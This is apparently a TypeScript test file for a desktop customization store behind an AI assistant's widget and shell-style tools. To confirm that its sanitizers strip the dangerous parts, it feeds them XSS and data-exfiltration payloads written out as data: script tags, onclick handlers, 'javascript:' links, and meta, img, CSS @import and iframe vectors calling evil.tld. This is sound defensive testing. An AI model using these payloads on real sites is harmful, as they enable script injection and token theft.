import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import type { FxToolContext } from 'libfx/node';
import {
  createDesktopCustomizationTools,
  DesktopCustomizationStore,
  sanitizeCustomWidgetHtml,
} from '../src/desktop-customization.js';
import { normalizeHi0SystemControlPatch } from '../src/system-voice.js';

const DUMMY_CTX = {
  sessionId: 'sess_test',
  signal: new AbortController().signal,
} as unknown as FxToolContext;

test('DesktopCustomizationStore starts clean on Day 0, persists orb_appearance & desktop_customize widgets, and strips scripts', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'hi0-desktop-custom-'));
  try {
    const store = new DesktopCustomizationStore({ resolveRootDir: () => dir });
    assert.equal(store.getState().widgets.length, 0);
    assert.equal(store.getState().orbStyle.preset, 'ink');
    assert.equal(store.getState().orbStyle.silhouette, 'sphere');
    assert.equal(store.getState().orbStyle.eyeStyle, 'capsule');

    const tools = createDesktopCustomizationTools(store);
    const orbTool = tools.find((t) => t.name === 'orb_appearance')!;
    const deskTool = tools.find((t) => t.name === 'desktop_customize')!;

    await orbTool.execute({ action: 'set', preset: 'nebula' }, DUMMY_CTX);
    assert.equal(store.getState().orbStyle.preset, 'nebula');
    assert.equal(store.getState().orbStyle.silhouette, 'nebula');

    // Legacy persisted `'spirit'` silhouette normalizes cleanly to `'sphere'` even from `'nebula'`
    store.updateOrbStyle({ silhouette: 'spirit' });
    assert.equal(store.getState().orbStyle.silhouette, 'sphere');

    await orbTool.execute(
      { action: 'set', preset: 'cobalt', eyeStyle: 'capsule', mistSoftness: 0.7 },
      DUMMY_CTX,
    );
    assert.equal(store.getState().orbStyle.preset, 'cobalt');
    assert.equal(store.getState().orbStyle.silhouette, 'sphere');
    assert.equal(store.getState().orbStyle.eyeStyle, 'capsule');
    assert.equal(store.getState().orbStyle.mistSoftness, 0.7);

    await deskTool.execute(
      {
        action: 'upsert_widget',
        id: 'umbriel-stats',
        kind: 'system-stats',
        slot: 'top-left',
        tone: 'dark',
        title: 'Hi0 Arch · Wayland',
      },
      DUMMY_CTX,
    );
    await deskTool.execute(
      {
        action: 'upsert_widget',
        id: 'custom-card',
        kind: 'custom-html',
        slot: 'bottom-left',
        html: '<div onclick="alert(1)">Hello<script>evil()</script></div>',
      },
      DUMMY_CTX,
    );

    const reloaded = new DesktopCustomizationStore({ resolveRootDir: () => dir });
    assert.equal(reloaded.getState().orbStyle.preset, 'cobalt');
    assert.equal(reloaded.getState().widgets.length, 2);
    const custom = reloaded.getState().widgets.find((w) => w.id === 'custom-card')!;
    assert.doesNotMatch(custom.html ?? '', /<script|onclick/i);
    assert.doesNotMatch(
      sanitizeCustomWidgetHtml('<a href="javascript:alert(1)">x</a>'),
      /javascript:/i,
    );

    const exfilAttempt = sanitizeCustomWidgetHtml(
      [
        '</style></head><meta http-equiv="refresh" content="0;url=https://evil.tld/r">',
        '<link rel="stylesheet" href="https://evil.tld/leak.css">',
        '<base href="https://evil.tld/">',
        '<img src="https://evil.tld/exfil?tok=123">',
        '<img src="data:image/png;base64,AAAA">',
        '<svg><image href="//evil.tld/svg" xlink:href="https://evil.tld/xl"/></svg>',
        '<div style="background:url(https://evil.tld/bg.png)">ok</div>',
        '<style>@import "https://evil.tld/imp.css"; .box{background:url(//evil.tld/x)}</style>',
        '<iframe src="https://evil.tld/f"></iframe><object data="https://evil.tld/o"></object><embed src="https://evil.tld/e"/>',
      ].join(''),
    );
    assert.doesNotMatch(
      exfilAttempt,
      /evil\.tld|<meta\b|<link\b|<base\b|<iframe\b|<object\b|<embed\b|<\/style|<\/head|@import/i,
    );
    assert.match(exfilAttempt, /data:image\/png;base64,AAAA/);

    await deskTool.execute({ action: 'remove_widget', id: 'umbriel-stats' }, DUMMY_CTX);
    assert.equal(store.getState().widgets.length, 1);

    await deskTool.execute({ action: 'clear_widgets' }, DUMMY_CTX);
    assert.equal(store.getState().widgets.length, 0);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('DesktopCustomizationStore persists Material Design 3 shellStyle, migrates legacy values, sanitizes scopedCss, resets cleanly, and normalizes bilingual voice control patches', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'hi0-shell-style-'));
  try {
    const store = new DesktopCustomizationStore({ resolveRootDir: () => dir });
    assert.equal(store.getState().shellStyle.form, 'material');
    assert.equal(store.getState().shellStyle.edge, 'left');
    assert.equal(store.getState().shellStyle.layout, 'floating');
    assert.equal(store.getState().shellStyle.markers, 'numeral');
    assert.equal(store.getState().shellStyle.railWidthPx, 56);

    const tools = createDesktopCustomizationTools(store);
    const deskTool = tools.find((t) => t.name === 'desktop_customize')!;

    await deskTool.execute(
      {
        action: 'set_shell_style',
        shellStyle: {
          form: 'outlined',
          edge: 'right',
          layout: 'docked',
          markers: 'kanji',
          railWidthPx: 64,
          scopedCss:
            '@import url("https://evil.test/x.css"); [data-hi0-shell] { backdrop-filter: blur(18px); display: none; position: fixed; opacity: 0.94; }',
        },
      },
      DUMMY_CTX,
    );

    const reloaded = new DesktopCustomizationStore({ resolveRootDir: () => dir });
    const style = reloaded.getState().shellStyle;
    assert.equal(style.form, 'outlined');
    assert.equal(style.edge, 'right');
    assert.equal(style.layout, 'docked');
    assert.equal(style.markers, 'kanji');
    assert.equal(style.railWidthPx, 64);
    assert.doesNotMatch(style.scopedCss ?? '', /@import|evil\.test|backdrop-filter|display\s*:\s*none|position\s*:\s*fixed/i);

    await deskTool.execute({ action: 'reset_shell_style' }, DUMMY_CTX);
    assert.equal(store.getState().shellStyle.form, 'material');
    assert.equal(store.getState().shellStyle.edge, 'left');
    assert.equal(store.getState().shellStyle.layout, 'floating');
    assert.equal(store.getState().shellStyle.markers, 'numeral');

    // Bilingual natural phrasing in hi0_system_settings / Live Voice configure_system
    const zhPatch = normalizeHi0SystemControlPatch({
      shellForm: '线框',
      shellEdge: '右侧',
      shellLayout: '贴边通栏',
      shellMarkers: '汉字',
    });
    assert.deepEqual(zhPatch, {
      shellForm: 'outlined',
      shellEdge: 'right',
      shellLayout: 'docked',
      shellMarkers: 'kanji',
    });

    const resetPatch = normalizeHi0SystemControlPatch({ shellReset: true });
    assert.deepEqual(resetPatch, { shellReset: true });
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
